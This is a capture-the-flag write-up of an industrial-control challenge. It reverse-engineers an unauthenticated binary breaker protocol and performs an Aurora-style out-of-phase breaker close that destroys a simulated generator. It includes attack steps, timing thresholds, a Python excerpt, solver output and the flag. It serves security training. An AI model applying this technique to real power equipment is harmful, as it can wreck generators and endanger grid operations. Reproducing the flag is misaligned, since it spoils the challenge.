# OT#002 — Breaker 52 (Substation-Breaker)

## Category
OT / ICS — custom binary TCP protocol (black-box reverse engineering + Aurora generator test)

Target: `169.58.126.107:6001`

## Summary

The generator tie breaker exposes an undocumented 5-byte binary protocol over TCP
with no authentication. Black-box probing recovered it completely:

**Request:** `cmd(1 byte) | arg(4 bytes)` — no length field, no framing, one request
per response. Unknown commands return a single `0xFF`.

**Responses:**

| cmd | Meaning | Response |
|---|---|---|
| `0x01` | telemetry | `status(1) | float32 LE gen_angle | float32 LE grid_angle | uint16 LE breaker_state` |
| `0x02` | open breaker | `0x00` |
| `0x03` | close breaker | `0x01` normal close, `0x02` **fault/destructive close** |
| `0x04` | status | `0x00` |
| `0x05` | incident log | `0x01` normally; after an Aurora event, a NUL-padded ASCII flag block |

`breaker_state` = `0` open, `1` normal closed, `256` (`0x0100`) closed-with-fault.

The synchronising check (ANSI device 25) is absent, as the briefing states. With the
breaker open, the generator and grid angles drift apart at ~5–6°/s. Closing the
breaker near **exactly 180°** of phase difference is the Aurora generator test: the
maximum torque transient destroys the machine, the controller latches a fault
(`cmd3 -> 0x02`, `breaker_state = 0x0100`), and `cmd5` returns the incident record
containing the flag. No memory corruption; the protocol simply permits it.

Calibration detail (found by sweeping closes across the drift): the controller only
faults when `|diff - 180°| < ~9°`. Closes at 170° or 190° return `0x01` and the phases
lock normally — the transient is only fatal at the opposite-polarity window.

## Steps

1. Connect to `169.58.126.107:6001`; there is no banner. Send 5-byte probes.
2. Brute-force the command byte `0x00..0xFF` with a zero argument. Valid: `0x01..0x05`;
   everything else returns `0xFF`.
3. Send `cmd 0x01` repeatedly: two little-endian float32 angles (generator, grid) that
   advance ~60°/s, plus a `uint16` breaker state.
4. `cmd 0x02` opens the breaker (state → 0). The two angles then drift apart.
5. Poll `cmd 0x01` until `(gen - grid) mod 360` is within a few degrees of 180°.
6. Send `cmd 0x03`. Response `0x02` and `breaker_state = 0x0100` confirm the Aurora
   event (a normal close returns `0x01` and the angles lock to each other).
7. Send `cmd 0x05` — the incident log now contains `CTF{...}`.

State is **per TCP connection**: every new socket starts with the breaker open at
`gen ≈ grid ≈ 0`, so an attempt can be repeated freely.

## Reproduce

```bash
python3 OT/ot002/solve.py             # defaults to 169.58.126.107:6001
python3 OT/ot002/solve.py <host> <port>
```

Verified output (fresh connection, 2026-10-29):

```
[*] connected to 169.58.126.107:6001
[*] telemetry: gen=0.57 deg grid=0.68 deg breaker=0
[*] cmd2 open breaker -> 00
[*] t=34.0s phase difference = 183.4 deg -> closing breaker
[*] cmd3 close -> 02
[*] post-close: breaker_state=256 gen=6.5 grid=187.1 (locked, destroyed)
[*] cmd5 incident log -> 129 bytes
[+] closed out of phase at 183.4 deg
[+] FLAG: CTF{604dfaa5b5ec40f71a4d1b6690b6f433}
```

Minimal protocol excerpt:

```python
s.sendall(b"\x02" + b"\x00"*4)            # open breaker
r = s.recv(64)                            # cmd1: 1 + 4 + 4 + 2 bytes
gen, grid = struct.unpack("<f", r[1:5])[0], struct.unpack("<f", r[5:9])[0]
if abs(((gen - grid) % 360) - 180) < 4:
    s.sendall(b"\x03" + b"\x00"*4)        # close out of phase -> 0x02
    print(s.recv(256))                    # cmd5 later returns the flag block
```

## Flag
`CTF{604dfaa5b5ec40f71a4d1b6690b6f433}`
